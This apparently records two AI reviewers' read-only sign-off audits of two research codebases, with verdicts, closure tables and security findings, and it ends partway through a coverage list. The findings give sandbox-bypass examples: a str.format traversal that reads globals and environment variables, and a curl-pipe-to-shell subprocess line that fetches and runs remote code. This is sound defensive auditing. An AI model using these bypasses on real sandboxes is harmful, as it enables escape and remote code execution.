# Blinded 2-Arch H4 Final Sign-Off Audit Critiques — `EXP-PC-WSC-V1.1` (R3) & `EXP-PC-WSC-SEQ` (R4)

- **Audit ID:** `AUDIT-PCWSC-FINAL-DEC06`
- **Date (UTC):** `2026-12-06T08:52Z`
- **Snapshot:** `$HOME/.cache/aletheia-snaps/pcwsc_final_audit/snap/` (`26` + `18` + `2` receipts = `46` files, `chmod -R a-w`, `diff -rq` = `0`, deleted post-verdict)
- **Clean-Prompt Discipline:** Zero model, vendor, reviewer-tier, CLI harness, or host-path tokens in external prompt (`PROMPT_FINAL_AUDIT.md`: `9,629 B`, `sha256: c41317b464593b16121870d001bebe755083b9a0c6b168c62b850e404c550fd6`, `BANNED_HITS: []`).

---

## Panel A — `vibe` (`mistral-large-4-0`, RO `--read-only --thinking low --timeout 480`)

- **Telemetry:** `rc=0`, `110.0s`, `9` assistant turns, `52` `file_system.read_file` mentions (`1` denied `file_system.bash`), raw log `387,890 B` (`sha256: 9e4d788d123d0a7f704d30303dcddaed8ebb934714d28674ae0cfd8260dabcd4`), extracted text `6,023 B` (`36` lines, `sha256: 7d1c190603ba5851e6cc8b20dfb5c9339fef8680e5bc39ef2612e595d4fb8761`), `homing=ORBITING p_fail=0.17 score=+0.65 (0.4ms)`
- **Raw Verdicts:** Study 1 (`pc-wsc-v1/` R3) **`PASS`** (`P0: 0 | P1: 0 | P2: 1`) | Study 2 (`pc-wsc-seq/` R4) **`PASS`** (`P0: 0 | P1: 0 | P2: 1`)

```markdown
All targeted code paths verified. Both studies' prior blocking items are closed at the source level. Producing the final audit report.

## STUDY 1 VERDICT (`pc-wsc-v1/` R3): **PASS** — `P0: 0 | P1: 0 | P2: 1`

### P1-1 / P1-2 closure table

| Item | Status | Evidence |
|---|---|---|
| P1-1 rho* diagnostic vs actuated crossover | CLOSED | `pcwsc_verify.py:548-743` `_verify_rho_star_mode_consistency` fail-closed (`RHO_STAR_MODE_MISMATCH`) across Tier-1 per-seed arms, 24 diagnostics, 5-row actuated sweep, and Tier-2a layers; `pcwsc_compiler.py:537-660` `run_actuated_rho_star_multiblock_point` genuinely quantizes BOTH `w_full_2b` (dense 2-bit Feistel) and `w_prune_3b` (3-bit kept + exact-0.0 tail enforced by `RHO_PRUNE_NONZERO` + counted `block16_prune_mask_1b_per_block_row` bits), actuates `executed_mode == selected_branch`, and scores out-of-sample `X_test` MSE; `STAGE1_VERDICT.json` records `tier1_diagnostic_prune_count=24`, sweep `3 prune + 2 full`, `actuated_all_beat_rejected_on_test=true`; `test_pcwsc.py:736-757` R5-M25 plants 5 genuine faults (diag mode flip, arm mode flip, sweep mode flip, ambiguous `selected_branch`, T2 tail flip) all caught |
| P1-2 R1 vs R2 baseline provenance | CLOSED | `pcwsc_verify.py:1121-1148` `r1_vs_r2_v1_baseline_provenance` carries both labeled value sets (R1 `N_CAL=192`: `0.4058/0.6204`, `0.5554/0.6344`, `+0.1757/+0.3337`, `174.253/79.53`; R2: `0.4048/0.6176`, `0.5471/0.6339`, `+0.1055/+0.2784`, `179.754/78.437`); matches `PREREG_AMENDMENT_V1_1.md:27-31`, `STAGE1_REPORT.md:41,53`, `STAGE1_VERDICT.json`, `PCWSC_V1_ENGINE_RECEIPT.md` — no conflicting unlabeled figures found in any doc read |

### Regression check
`STAGE1_VERDICT.json` internally consistent: lock hashes (`624450…`/`1a9650…`/`1ed54b…`) match receipt; KG-1/2/3/5/6 true, KG-4 honestly false at 2b/3b; RSS `2396.07 < 2560`; `N_cal=512, n_cal_over_k=8.0, wishart_8k_satisfied=true`; certs 48/48 T1 + 32/32 T2a all-hold with max slack `2.687x ≤ 3.0`; `r5_mutants_killed=25/25` including R5-M25.

### Findings
- **P2 (non-blocking) — S1-F1:** External audit reports cited by the receipt (`AUDIT_PCWSC_V1_DEC05.md:54-56`, `AUDIT_PCWSC_V1_R2_DEC06.md`) are not present in this snapshot, so the R1 baseline's primary source is taken on faith from the receipt/amendment cross-references. No internal contradiction found; minimal fix would be vendoring those two audit reports into the study directory.

## STUDY 2 VERDICT (`pc-wsc-seq/` R4): **PASS** — `P0: 0 | P1: 0 | P2: 1`

### P1-1 AST lock + receipt:68 closure table

| Item | Status | Evidence |
|---|---|---|
| `audit_pure_q_ast` completeness (both profiles) | CLOSED | `pcwsc_seq_verify.py:1161-1555`: Pass 1 bans dotted imports (`AST_BAD_IMPORT`), `asname` stdlib shadowing (`AST_ALIAS_SHADOW`), `pcwsc_seq_oracle` re-export limited to `Q_ORACLE_PURE_Q_EXPORTS` (no `json`/`sys`/`OracleError`/`main`); Pass 2 bans nested attr chains (`AST_NESTED_ATTR`) outside explicit 3-tuples/`Q_EMITTER_ALLOWED_NONMOD_NESTED_PAIRS`, all dunders except `__name__`, `sys.modules`, `os.environ` mutation, `sys.path` except exact `_SCRIPT_DIR` insert, and Path metadata via `Q_BANNED_ATTRS` + `_collect_path_vars` + `Q_PATH_ALLOWED_INSTANCE_ATTRS` (only `read_bytes/read_text/write_bytes/write_text/parent/mkdir/is_file` — no `stat`/`resolve`/`exists`); Pass 3 bans `*args`/`**kwargs` (`AST_CALL_UNPACK`), restricts `subprocess.run` to 1 positional + safe kwargs (`AST_SHELL_EXEC`), and locks `json.loads` to exact `parse_exact_rational_str`/`reject_json_constant` hooks (`AST_FLOAT_JSON_LOADS`); `test_pcwsc_seq.py:772-843` `test_r5_m21` exercises ~38 bad mutants (incl. `pcwsc_seq_oracle.sys.modules['subprocess'].run(...)`, `Path('.').parent.stat()`, `subprocess.run('id', **kw)`) + 3 good cases, all behaving as expected |
| Receipt:68 SHA-256 typo | CLOSED | `PCWSC_SEQ_DEPTH_RECEIPT.md:68` reads `test_pcwsc_seq.py`: `5ad1fdc15e5b1e88805a2c4e260a7ccd3678a128fa54d9ffd0a191d861404f70` — exact 64-hex match to the required value |

### Regression check
`verify_cert_json_parity` (`pcwsc_seq_verify.py:1810-1918`) enforces 14-array + scalar Nat parity, independent median-slack recomputation, and byte-exact re-emission (`CERT_EMIT_PARITY_MISMATCH`); `_load_audited_study_modules` (`L1695-1753`) rejects symlinks, AST-audits before loading, restores `sys.modules`/`sys.path`, and checks `__file__`/SHA/binding parity; `main()` (`L2446-2449`) raises `STATIC_WRITE_FORBIDDEN` for `--static-lean --write` and never claims live PASS in static mode; `STAGE1_VERDICT.json` consistent with receipt (237+29 theorems, 28/28 tests, RSS 2306.49 MiB, honest `KG-CERT-REAL=false`).

### Findings
- **P2 (non-blocking) — S2-F1:** `pcwsc_seq_verify.py` emitter profile still permits `subprocess.run` (single positional arg, no `shell`) and `os.environ.get`/`Path.write_*`; these are constrained by the allowlists but remain the largest residual capability surface in the emitter. No bypass demonstrated — all tested escape vectors fail closed. No change required for sign-off.

## COVERAGE
- **Study 1:** `PCWSC_V1_ENGINE_RECEIPT.md` (92/92); `pc-wsc-v1/PREREG_AMENDMENT_V1_1.md` (63/63); `STAGE1_REPORT.md` (60/60); `ISSUE_PCWSC_V1.md` (49/49); `prereg_amendment_v1_1.json` (75/75); `STAGE1_VERDICT.json` (full); `pcwsc_verify.py` L1-120, L540-750, L1100-1160, L1400-1460; `test_pcwsc.py` L700-800; `pcwsc_lab.py` L1-720 (full); `pcwsc_compiler.py` L451-851 (incl. full `run_actuated_rho_star_multiblock_point`).
- **Study 2:** `PCWSC_SEQ_DEPTH_RECEIPT.md` (69/69); `pc-wsc-seq/STAGE1_REPORT.md` (63/63); `STAGE1_VERDICT.json` (319/319); `pcwsc_seq_verify.py` L115-275, L925-1555, L1700-1850, L1901-2458; `test_pcwsc_seq.py` L744-843; `pcwsc_seq_oracle.py` L1-120; `pcwsc_seq_cert_emitter.py` L1-110.
- Artifact JSONs (`tier1_results.json`, `tier2a_smollm2_results.json`, `pcwsc_seq_*_results.json`) were deliberately not bulk-read per constraints; their integrity is anchored via the SHA-256 manifests and fail-closed re-derivation paths cited above.
```

---

## Panel B — `hermes` (`deepseek/deepseek-v4.1-flash-1017`, `--read-only --timeout 720`)

- **Telemetry:** `rc=0`, `193.0s`, raw output `24,143 B` (`265` lines, `sha256: 514fe8f94a09db258ce909bca93f6a56611c0111b4057c298354441245d96388`), `homing=ORBITING p_fail=0.22 score=+0.56 (0.3ms)`
- **Raw Verdicts:** Study 1 (`pc-wsc-v1/` R3) **`FIX_REQUIRED`** (`P0: 0 | P1: 1 | P2: 3`) | Study 2 (`pc-wsc-seq/` R4) **`FIX_REQUIRED`** (`P0: 0 | P1: 1 | P2: 2`)

```markdown
# FINAL SIGN-OFF AUDIT — READ-ONLY

Scope note: I read source only. I could not recompute SHA-256 digests (no shell permitted), so hash findings are limited to format/length and cross-document agreement.

## STUDY 1 VERDICT (`pc-wsc-v1/` R3)

**FIX_REQUIRED — P0: 0 | P1: 1 | P2: 3**

P1‑1 is genuinely closed for Tier 1 (logging + recomputation + actuated sweep + R5‑M25), but **not** for Tier 2a: the "diagnostic vs executed mode" fields are never written by the Tier‑2a producer and the verifier substitutes defaults, so the reported "16/16 agreement" is entailed by the verifier rather than observed. P1‑2 is fully closed.

### P1‑1 closure table

| # | Criterion | Status | Evidence |
|---|---|---|---|
| 1 | T1 dense arms log diagnostic vs executed | CLOSED | `pcwsc_lab.py:374-381` passes `executed_mode=DENSE_EXECUTED_MODE, actual_quant_path=DENSE_QUANT_PATH`; `:430-439` wraps `compute_rho_star_decision` in `format_rho_star_diagnostic_record`; `pcwsc_verify.py:566-618` requires both keys with no fallback and re-derives the branch |
| 2 | Actuated sweep constructs both branches | CLOSED | `pcwsc_compiler.py:559-601` (kept/tail split, 3‑bit kept + exact `0.0` tail at `:588-589`, `mask_extra_bits = m*n_blocks*1` at `:579`, budget `:604-609`); 5 tail regimes at `pcwsc_lab.py:451-461` |
| 3 | `executed_mode == selected_branch`, genuine actuation | CLOSED | `pcwsc_compiler.py:612-625` selects `w_exec`/`actual_quant_path` from `selected_branch`; `pcwsc_verify.py:647-656` fail-closed on mode/path |
| 4 | `29/16 <= 9/4` bpw for prune branch | CLOSED | `pcwsc_compiler.py:606-609,644-648`; `m=32,k=64` gives `32*112+128=3712`, `/2048 = 29/16`; dense `4608/2048 = 9/4` |
| 5 | 3/5 prune + 2/5 dense, 5/5 out-of-sample wins | CLOSED (artifact-level) | `pcwsc_verify.py:673-686` requires `mse_exec <= mse_rej` and both branches exercised; counts rendered from verdict in `STAGE1_REPORT.md:41` ("`3` `prune_plus_hi` … + `2` `full_quant_feistel`") |
| 6 | `_verify_rho_star_mode_consistency` fail-closed over Tier 1 **and** Tier 2a | **PARTIAL** | T1 strict (`:581-622`); T2 fail-open defaults at `:699` and `:715`, and `:716-720` forces agreement — see P1‑S1‑1 |
| 7 | R5‑M25 plants genuine faults | CLOSED | `test_pcwsc.py:736-757` (five sub-mutations: diag mode, arm mode, sweep mode, ambiguous `selected_branch`, T2 rho/tail); `EXPECTED_R5_MUTANTS = 25` at `:75`, M01–M25 counted |
| 8 | Docs/receipt match artifact reality | **PARTIAL (T2 only)** | `PCWSC_V1_ENGINE_RECEIPT.md:51`, `PREREG_AMENDMENT_V1_1.md:60`, `STAGE1_REPORT.md:41` all claim Tier‑2a logs `executed_dense_mode`; producer does not |

### P1‑2 closure table (R1 vs R2 provenance)

| Criterion | Status | Evidence |
|---|---|---|
| R1 numbers labelled pre-fix | CLOSED | `PREREG_AMENDMENT_V1_1.md:28` — "R1 Pre-Fix Baseline (`2026-12-06T06:15Z`, pre-`P1-10` `N_CAL=192`…)": `0.4058/0.6204`, `0.5554/0.6344`, `+0.1757/+0.3337`, `174.253`, `79.530` |
| R2 numbers labelled re-run | CLOSED | `PREREG_AMENDMENT_V1_1.md:29` — "R2 Post-Fix V1 Re-Run Erratum (`P1-10` `N_CAL=512=8K`…)": `0.4048/0.6176`, `0.5471/0.6339`, `+0.1055/+0.2784`, `179.754`, `78.437` |
| Verdict carries both dicts | CLOSED | `pcwsc_verify.py:1117-1140` (`r1_values` literals vs `r2_values` read from `t1_2b`/`t2_2b`) |
| Report renders both | CLOSED | `pcwsc_verify.py:1423` (single line, explicitly "originally quoted … current R2 …"); `STAGE1_REPORT.md:42` matches verbatim |
| Receipt states both | CLOSED | `PCWSC_V1_ENGINE_RECEIPT.md:52` — both sets with `N_CAL` labels |
| No conflicting unlabelled figure | CLOSED | Every figure in the 6 core docs read (receipt, amendment md/json, report, verdict head, ISSUE) maps to R1 or R2; `STAGE1_REPORT.md:16-17` uses R2 consistently |

### Findings

**P1‑S1‑1 — Tier‑2a rho\* provenance is asserted, not logged; verifier fails open (P1)**

Evidence (producer), `pc-wsc-v1/pcwsc_real_model.py:764-768`:

```
        rho_star_layers.append({
            "layer": f"layers.{spec[0]}.{spec[1]}",
            "A8": compute_rho_star_decision(w_a3, w_a8_by_b[2], w_a8_by_b[3], x_cal_fit),
            "A8_dual": compute_rho_star_decision(w_a3, w_a8d_by_b[2], w_a8d_by_b[3], x_cal_fit),
        })
```

`compute_rho_star_decision` returns only `alpha_lo_cal, alpha_hi_cal, rho_star, rho_layer_tail50, selected_branch` (`pcwsc_compiler.py:242-248`). No `diagnostic_rho_star_recommendation`, no `executed_dense_mode`, no `actual_quant_path`.

Evidence (verifier), `pc-wsc-v1/pcwsc_verify.py:699` and `:715-720`:

```
            diag = rec.get("diagnostic_rho_star_recommendation", rec.get("selected_branch"))
...
            exec_m = rec.get("executed_dense_mode", _DENSE_EXECUTED_MODE)
            require_ok(
                exec_m == _DENSE_EXECUTED_MODE and diag == exec_m,
                "RHO_STAR_MODE_MISMATCH",
                f"T2 {row.get('layer')} {arm_name} logged {diag!r} while executing {exec_m!r}",
            )
```

Failure mode: the required field is absent in the artifact, so `rec.get(...)` silently supplies `full_quant_feistel`. The same block then requires the re-derived recommendation to equal that default. Consequently:

- the reported "Tier 2a `16/16` `full_quant_feistel` matching executed dense mode" (`PCWSC_V1_ENGINE_RECEIPT.md:51`, `PREREG_AMENDMENT_V1_1.md:60`, `STAGE1_REPORT.md:41`) is not an observed statistic — it is the only admissible outcome. If a layer's cal-only `rho*` honestly recommended `prune_plus_hi`, `diag == exp_diag` passes at `:710-714`, then `:716-720` aborts the whole run with `RHO_STAR_MODE_MISMATCH`.
- the "explicitly log `executed_dense_mode`" claim is false for Tier 2a; there is no field to log and nothing to cross-check. R5‑M25 never plants a *missing* T2 field (its T2 sub-mutation changes `rho_layer_tail50`/`selected_branch`, `test_pcwsc.py:753-756`), so the fallback path is untested.

This does not change any number: Tier‑2a quantization is unconditionally the dense Feistel path (`pcwsc_real_model.py:668-670` and `:722-724`), so the substance ("dense executed") is true. What is broken is the provenance/falsifiability claim, in the exact dimension P1‑1 was raised about.

Minimal fix: (1) in `pcwsc_real_model.py:764-768`, wrap each call in `format_rho_star_diagnostic_record(compute_rho_star_decision(...), executed_dense_mode=DENSE_EXECUTED_MODE, actual_quant_path=DENSE_QUANT_PATH)`; (2) in `pcwsc_verify.py`, replace both `.get(...)` calls with direct subscripts, add `act_p == _DENSE_QUANT_PATH` to the T2 `require_ok`, and change `:716-720` to require `exec_m == _DENSE_EXECUTED_MODE` while *recording* `diagnostic_matches_executed = (diag == exec_m)` and counting divergences instead of aborting.

**P2‑S1‑1 — rho\* arithmetic is never re-derived; `alpha_hi` is silently clamped (P2)**

`pc-wsc-v1/pcwsc_compiler.py:230`:

```
    alpha_hi = min(alpha_lo * 0.999999, max(1e-12, err_hi_sq / sig_sq))
```

`pc-wsc-v1/pcwsc_verify.py:599-608` (and `:641-646` for the sweep) recompute the branch only from `rho_layer_tail50 < rho_star`:

```
            exp_diag = (
                _PRUNE_EXECUTED_MODE
                if float(rec["rho_layer_tail50"]) < float(rec["rho_star"])
                else _DENSE_EXECUTED_MODE
            )
```

The identity `rho_star == (alpha_lo - alpha_hi) / (1 - alpha_lo)` and the ordering `alpha_hi <= alpha_lo` are never checked. Failure mode: an artifact can report internally inconsistent `alpha_lo_cal`/`alpha_hi_cal`/`rho_star` (these are quoted as evidence in `STAGE1_REPORT.md:41` and the verdict) and still pass, because only `rho_star` is used for the branch test; independently, `:230` rewrites a genuinely worse 3‑bit arm as slightly better, biasing `rho_star` upward toward `prune_plus_hi`.

Minimal fix: assert `Fraction` identity `alpha_lo > alpha_hi > 0` and `abs(rho_star - (alpha_lo-alpha_hi)/(1-alpha_lo)) <= 1e-9` for every T1 diagnostic row and every sweep row before the branch test; return and require a `alpha_hi_clamped: false` flag from `compute_rho_star_decision` (remove the clamp, or log `alpha_hi_raw`).

**P2‑S1‑2 — Same `str.format` attribute-traversal hole in the Study‑1 oracle AST audit (P2)**

`pc-wsc-v1/pcwsc_verify.py:407-410` bans dunders only as attribute nodes:

```
        elif isinstance(node, ast.Attribute):
            require_ok(node.attr not in _ORACLE_BANNED_DUNDERS, "ORACLE_BANNED_DUNDER", f"Forbidden dunder .{node.attr}")
            if isinstance(node.value, ast.Name) and node.value.id == "math":
```

`_ORACLE_BANNED_DUNDERS` (`:89-93`) and `_ORACLE_BANNED_NAMES` (`:84-88`) contain no `format`, and string constants are unchecked. `X = "{0.__globals__[sys]}".format(some_func)` therefore passes with no `Attribute` node for `__globals__`. Impact is disclosure only (attribute/global read into a string; no float or callable obtained) but it contradicts "hardened AST audit" in `STAGE1_REPORT.md:46`. Minimal fix: add `"format"`, `"format_map"` to `_ORACLE_BANNED_DUNDERS`/`_ORACLE_BANNED_NAMES` (the oracle uses neither), or reject `ast.Constant` strings containing `{` + `.`/`[` on any `.format` receiver.

**P2‑S1‑3 — Stale R5 count in docstring (P2)**

`pc-wsc-v1/test_pcwsc.py:512`: "Execute 24 domain-valid R5 planted-fault mutants" while `:75` sets `EXPECTED_R5_MUTANTS = 25` and `:6` says 25; M01–M25 are all present. Cosmetic; fix the docstring.

### Regression check (Study 1)

- `prereg_pcwsc_v1.json:146-220` — H1 metric 3‑tuple, H2/H3/H4 thresholds, KG‑1..KG‑6, `min_lean_theorems=120`, `min_r5_mutants=12`, `synthetic_seeds=12`, `zero_floats_in_exact_oracle=true`. H1 falsified is recorded in `prereg_amendment_v1_1.json:39` (`v1_disposition`), `STAGE1_REPORT.md:16`, verdict head. OK.
- `H1_V1_1 = PARTIAL_FRAGILE` — justified by the axis breakdown visible in `STAGE1_VERDICT.json`: `t1_2b_target_gain_vs_a4_ok:false`, `t1_3b_target_gain_vs_a4_ok:false`, `t2_2b_target_gain_vs_a4_ok:false`, `t2_3b_target_gain_vs_a4_ok:true`; `pcwsc_verify.py:1002-1015` returns VERIFIED only if all 12 target/quality axes pass, PARTIAL only via the documented A4_feistel/T2‑3b fallback. Honest.
- KG‑4 = False at both widths (`pcwsc_verify.py:889-891`, `STAGE1_REPORT.md:28`). OK.
- A5 64‑bit counting — `prereg_amendment_v1_1.json:2-8`; `pcwsc_verify.py:499-501` requires `ex == 64 and eff > nom`; `:532` same for T2a; `A8 == A8_dual < A5` at `:540-544`. OK.
- A7 `G=I` Cholesky parity — `pcwsc_compiler.py:193-203` routes `G=I` through `compute_actgram_block16_gains`; `test_pcwsc.py:836-839` asserts `max|g| < 1e-14`. OK.
- `N_cal = 8K` T1 / sub‑Wishart T2a — `pcwsc_lab.py:68,641-643`; `pcwsc_verify.py:1108-1113`; T2a disclosure `pcwsc_real_model.py:944`. OK.
- RSS `< 2560 MiB` — enforced fail-closed at `pcwsc_verify.py:786-789`; value `2396.1` in report/receipt. OK.
- `80/80` a-priori certs, no eval peeking / no ULP pad — `pcwsc_verify.py:791-835` re-verifies 48 T1 + 32 manifest certs and asserts `eval_peeking is False`, `ulp_padding_applied is False`; `build_apriori_cal_cert` signature (`pcwsc_compiler.py:893-907`) has no `x_eval`; `test_pcwsc.py:919-944` asserts that structurally. OK.
- C11 dimension guards — present at `c11/pcwsc_kernel.c:88-92` (`INVALID_HAD163_DIMS`) and `:120-123` (`INVALID_GEMV_DIMS`), both `exit(3)`. OK.
- Oracle AST audit — `pcwsc_verify.py:361-410`: floats/complex, `ast.Div`, `AugAssign / **`, non-negative-int-only `**`, aliased imports, math allowlist, dunder ban. OK except P2‑S1‑2.
- `25/25` R5 — `test_pcwsc.py:75`, M01–M25, base fixture asserts `STAGE1_VERIFIED` first (`:520-528`). OK.
- Lean `233+42=275` — **not independently counted** (Lean files outside the read manifest); relied on `STAGE1_REPORT.md:21`, `PCWSC_V1_ENGINE_RECEIPT.md:29-30`, and `pcwsc_verify.py:301-348,1428-1429` which do enforce set-equality/count at runtime. Recorded as a coverage gap, not a finding.

---

## STUDY 2 VERDICT (`pc-wsc-seq/` R4)

**FIX_REQUIRED — P0: 0 | P1: 1 | P2: 2**

The R3 AST hardening closes every vector it explicitly enumerates (module re-export, nested chains, dotted/alias imports, `__builtins__`, `**kwargs`/`*args`, `json.loads` hooks, `Path.stat`/`lstat`/`st_*`, `os.stat`, `getmtime`, `resolve`/`exists`), and the 38+3 mutant suite genuinely exercises them. One traversal primitive outside attribute syntax remains: `str.format` field names. That is a completeness failure of the same control the P1‑1 closure rests on, so P1‑1 is not fully closed.

### P1‑1 closure table (AST lock + receipt:68)

| Vector | Status | Evidence |
|---|---|---|
| `pcwsc_seq_oracle.<stdlib>` leakage (`json`, `sys`, `Fraction`, `main`, `OracleError`) | CLOSED | `Q_ORACLE_PURE_Q_EXPORTS` (`verify.py:133-149`) + `Q_EMITTER_ALLOWED_ATTRS["pcwsc_seq_oracle"]` (`:223`) + `AST_BANNED_FROM_IMPORT` (`:1212-1217`); mutants 1–11 in `test_pcwsc_seq.py:783-793` |
| Nested `ast.Attribute` chains | CLOSED | `verify.py:1421-1426` (`AST_NESTED_ATTR`), `:1469-1480` (non-module pairs only `("parent","mkdir")`, `("stdout","strip")`) |
| Dotted imports (`import a.b`) | CLOSED | `verify.py:1176` — `v_require("." not in alias.name, "AST_BAD_IMPORT", ...)` |
| `alias.asname` stdlib shadowing | CLOSED | `verify.py:1180-1187`, `:1225-1232`; mutant `from hashlib import sha256 as os` at `test:800` |
| `__builtins__` / non-`__name__` dunders | CLOSED | `Q_BANNED_BUILTINS` (`:150-156`), `:1355-1359` |
| `*args` / `**kwargs` unpacking | CLOSED | `verify.py:1531-1540` (`AST_CALL_UNPACK`) |
| `subprocess.run` `shell=`/`**kw` | CLOSED (kw only — see P2‑S2‑1) | `verify.py:1508-1523` |
| `json.loads` exact hooks | CLOSED | `_is_allowed_json_loads_call` (`:1119-1145`), `:1497-1507` |
| `Path.stat`/`lstat`/`st_*`/`os.stat`/`getmtime`/`resolve`/`exists` | CLOSED | `Q_BANNED_ATTRS` (`:157-178`), `_collect_path_vars` (`:1087-1116`), `:1481-1486`; mutants 18–28 at `test:813-822` |
| `getattr`, `AugAssign /= **=`, `NamedExpr`, comprehensions, lambdas | CLOSED | `:150-156`; `:1264-1265`; `:1287-1294`; `:1488-1490` |
| **`str.format` / `format_map` field-name traversal** | **NOT CLOSED** | see P1‑S2‑1 |
| Oracle & emitter conform cleanly | CLOSED | Full reads: no float literals, only `//`/`Fraction`, all imports inside `Q_*_ALLOWED_MODULES`; `test_pcwsc_seq.py:296-300` asserts both audits return ok |
| `test_r5_m21` = 38 bypasses + 3 positives | CLOSED (counted) | `test:781-823` — I counted exactly 38 bad cases and 3 good cases |
| `PCWSC_SEQ_DEPTH_RECEIPT.md:68` 64‑hex SHA | CLOSED | `:68` = `d8cf73eb…0ae6c1ed` (64 chars, 8×8); `:69` = `5ad1fdc1…61404f70` (64 chars). No 63‑char digest remains. (Values not recomputable here.) |

### Findings

**P1‑S2‑1 — `str.format` field-name traversal defeats `AST_BANNED_ATTR` / the dunder ban (P1)**

Evidence, `pc-wsc-seq/pcwsc_seq_verify.py:1281-1282` (string constants are never inspected):

```
        if isinstance(node, ast.Constant):
            v_require(not isinstance(node.value, (float, complex)), "AST_FLOAT_CONST", f"Float/complex literal in {py_path.name}")
```

and the only attribute gate, `:1353-1359`:

```
        if isinstance(node, ast.Attribute):
            v_require(node.attr not in Q_BANNED_ATTRS, "AST_BANNED_ATTR", f"Banned attr {node.attr!r} in {py_path.name}")
            v_require(
                not (node.attr.startswith("__") and node.attr.endswith("__") and node.attr != "__name__"),
                "AST_BANNED_ATTR",
                f"Banned dunder attr {node.attr!r} in {py_path.name}",
            )
```

`"format"` is absent from `Q_BANNED_ATTRS` (`:157-178`) and from `Q_BANNED_BUILTINS` (`:150-156`). For `"{...}".format(f)` the receiver is a `Constant`, so `_resolve_dotted_ref` returns `None`, `node.value` is not an `Attribute`, and `_is_path_expr` is false — no `v_require` in the `else` branch (`:1468-1486`) fires and Pass 3 has nothing to check.

Bypass (emitter profile, passes today):

```
import os
def f(): return 1
X = "{0.__globals__[os].environ[HOME]}".format(f)
```

`str.format` field names implement `getattr` + `__getitem__` chains (`{0.a}`, `{0[a]}`), so `__globals__`, `__class__`, `os.environ` and arbitrary global/env keys are read with **zero `ast.Attribute` nodes** for the banned names and **zero `getattr` calls**. The resulting string is a plain `str` that the emitter can embed in `artifacts/smollm2_seq_depth_cert.lean` — and because `verify_cert_json_parity` re-emits with the *same* audited emitter and compares bytes (`:1917-1925`), a self-consistent exfil payload still passes.

Impact: defeats the "zero dunder attribute access / no stdlib leakage" guarantee that gates `KG-HYGIENE` and `overall_integrity_pass` (`:2152-2162`); enables reading `__globals__`, class internals, `os.environ` (thereby also sidestepping the `os.environ`-only-`.get` rule at `:1389-1406`) into a study artifact. No code execution or float-object creation was found (values are stringified, never called), so no numeric result is affected.

Minimal fix: add `"format"` and `"format_map"` to `Q_BANNED_ATTRS`, and `"format"` to `Q_BANNED_BUILTINS` (neither audited file calls them; the emitter uses only f-strings and `format_q`). Optional hardening: reject `ast.Mod` whose left operand is a `str` constant and `ast.FormattedValue.format_spec` containing `f`/`%` if literal float stringification must also be excluded.

**P2‑S2‑1 — `AST_SHELL_EXEC` validates keywords but never the argv payload (P2)**

`pc-wsc-seq/pcwsc_seq_verify.py:1514-1523`:

```
            v_require(
                len(node.args) == 1
                and not any(isinstance(a, ast.Starred) for a in node.args)
                and all(
                    kw.arg is not None and kw.arg != "shell" and kw.arg in Q_SUBPROCESS_RUN_ALLOWED_KW
                    for kw in node.keywords
                ),
                "AST_SHELL_EXEC",
                f"subprocess.run shell/unpacking/disallowed args forbidden in {py_path.name}",
            )
```

`subprocess.run(["/bin/sh", "-c", "curl -s http://x | sh"])` is a single positional `list` argument with no keywords and passes. The 9‑positional‑args mutant (`test:805`) and the `executable=` mutant (`:806`) are caught, but the argv list contents are not constrained, so the receipt's "strict `subprocess.run` (`AST_SHELL_EXEC`)" (`PCWSC_SEQ_DEPTH_RECEIPT.md:29`) is stronger than the check. The emitter only needs `lake`/`lean`/`leanchecker` (`pcwsc_seq_cert_emitter.py:721-722,747-749,772-773`).

Minimal fix: require `node.args[0]` to be a `List`/`Tuple` literal of `Constant` strings whose first element's basename is in `{"lake","lean","leanchecker"}`, with a narrow exception for a variable assigned from `_find_executable(...)`.

**P2‑S2‑2 — Receipt/report label `payload_sha256` as the file `sha256` for artifacts (P2)**

`pc-wsc-seq/STAGE1_REPORT.md:62-63` prints "`artifacts/pcwsc_seq_synthetic_results.json`: sha256 `6ece5140…`" and "`…real_results.json`: sha256 `c312b8d0…`". Those are the **payload** digests; the receipt lists the *file* digests separately as `b236a8aa…` (`PCWSC_SEQ_DEPTH_RECEIPT.md:62`) and `2f200a76…` (`:63`), with the payload values in parentheses. Same-named-different-value labelling across two documents; no verification depends on it. Minimal fix: render `payload_sha256` (and, if desired, `file_sha256`) explicitly in `render_stage1_report` (`verify.py:2408-2409`).

### Regression check (Study 2)

- `verify_cert_json_parity` (`verify.py:1805-1925`): 20 scalar `Nat` defs (`:1832-1853`), 14 arrays (`:1860-1894`: S3 4, S2 4, S1 3, `S3_overfit` 3), 4 `ComputedBounds` structural patterns (`:1896-1897`), 2 computed-bits patterns (`:1899-1901`), 4 median-slack defs recomputed from JSON (`:1903-1915`), byte-exact re-emission (`:1917-1925`). Matches the manifest's "14 arrays + 20 scalars + 4 + 2 + 4"; the receipt's "26 scalar/computed defs" (`:26`) is the first-pass group (20+4+2), with the 4 slack defs checked in the separate loop — consistent, not a miscount.
- `_load_audited_study_modules` (`:1681-1744`): resolves paths, rejects escape/symlink, audits both files **before** `spec_from_file_location` load, restores `sys.path`/`sys.modules`, verifies `__file__` and pre/post SHA-256, and binds emitter→oracle `q_verify_depth_certificate` identity. OK.
- Strict finite JSON: `_parse_float_strict` (`:431-439`) rejects inf/underflow/`-0.0`; `_reject_json_constant` (`:427-428`); `reject_duplicate_keys` in the audited oracle (`oracle:608-613`). OK.
- `clean_lean_source` (`:495-687`): nested `/- -/`, `--`, raw `r#"…"#`, `ident!"…"`/`ident! "…"`/`dbg_trace "…"` with `interp_stack`, char literals, Unicode `Cf` rejection, unclosed → fail. OK.
- Theorem manifests: 237 exact names (`EXPECTED_LIB_THEOREMS`, `:265-306`) + 24 signatures (`:308-333`); 29 cert theorems (14 fixed + 15 directional slots) (`:335-415`); `kg_lean_static_pass` cross-checks 237 and 29 (`:2128-2132`). `237+29=266`. OK.
- `--static-lean` never passes and refuses `--write` (`:2159`, `:2423-2424`); asserted at `test:665-667` and `:534-536`. OK.
- 28/28 tests: 7 core (`test:241-348`) + 21 R5 (`m01`–`m21`, `:351-839`). OK.
- Earlier P2 items (P2‑1 `Q0 : Nat`, P2‑2 `DEFAULT_NUM_LAYERS`, P2‑6 ratio parity, P2‑7 exact `1/1024`, P2‑8 tgt-cos column, P2‑9 bounded exponents) — P2‑6/P2‑7 visible in `verify.py:2018-2023` and `test:217-219`; P2‑9 in `oracle:108-112`; no regressions introduced by the R3 changes observed in the files read.

---

## COVERAGE

Study 1 (`pc-wsc-v1/` + receipt), files read in full unless noted:

- `PCWSC_V1_ENGINE_RECEIPT.md` 1-92
